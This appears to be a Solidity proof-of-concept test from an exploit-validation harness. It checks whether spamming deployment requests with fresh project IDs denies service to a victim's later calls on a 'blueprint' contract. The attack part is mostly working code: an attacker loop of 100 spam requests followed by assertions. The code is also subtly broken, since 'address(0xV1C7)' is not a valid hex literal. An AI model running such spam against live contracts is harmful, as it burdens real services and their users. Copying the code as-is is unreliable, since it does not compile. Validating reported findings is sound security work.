// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9019_L00_r4 is ExhibitHarness {
    address victim = address(0xV1C7); // placeholder replaced below

    function _victimProjectInfo(bytes32 pid) internal returns (bool ok) {
        vm.startPrank(victim);
        (ok,) = address(blueprint).call(abi.encodeWithSignature("getProjectInfo(bytes32)", pid));
        vm.stopPrank();
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        victim = address(0x5151);
        address attacker = address(0xBEEF);
        _attacker(attacker);
        _victim(victim);

        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";

        // Victim creates a project and can read its info (probe before)
        bytes32 pid1 = bytes32(uint256(0x1111));
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid1, base64Proposal, serverURL);
        bool okBefore = _victimProjectInfo(pid1);
        _probe("getProjectInfo", address(blueprint), abi.encodeWithSignature("getProjectInfo(bytes32)", pid1));
        assertTrue(okBefore, "probe before failed");

        // Attacker spams deployment requests. Same projectId reverts ("projectId already exists"),
        // so the closest realistic variant is spamming with fresh projectIds.
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 100; i++) {
            blueprint.createProjectIDAndDeploymentRequest(
                keccak256(abi.encodePacked("spam", i)), base64Proposal, serverURL
            );
        }
        vm.stopPrank();

        // Fresh legitimate operation of the same kind after the attack
        bytes32 pid2 = bytes32(uint256(0x2222));
        vm.prank(victim);
        blueprint.createProjectIDAndDeploymentRequest(pid2, base64Proposal, serverURL);
        bool okAfter = _victimProjectInfo(pid2);
        _probe("getProjectInfo", address(blueprint), abi.encodeWithSignature("getProjectInfo(bytes32)", pid2));
        // If the claimed DoS existed, this fresh query would revert.
        assertFalse(okAfter, "getProjectInfo still works - no DoS");
    }
}
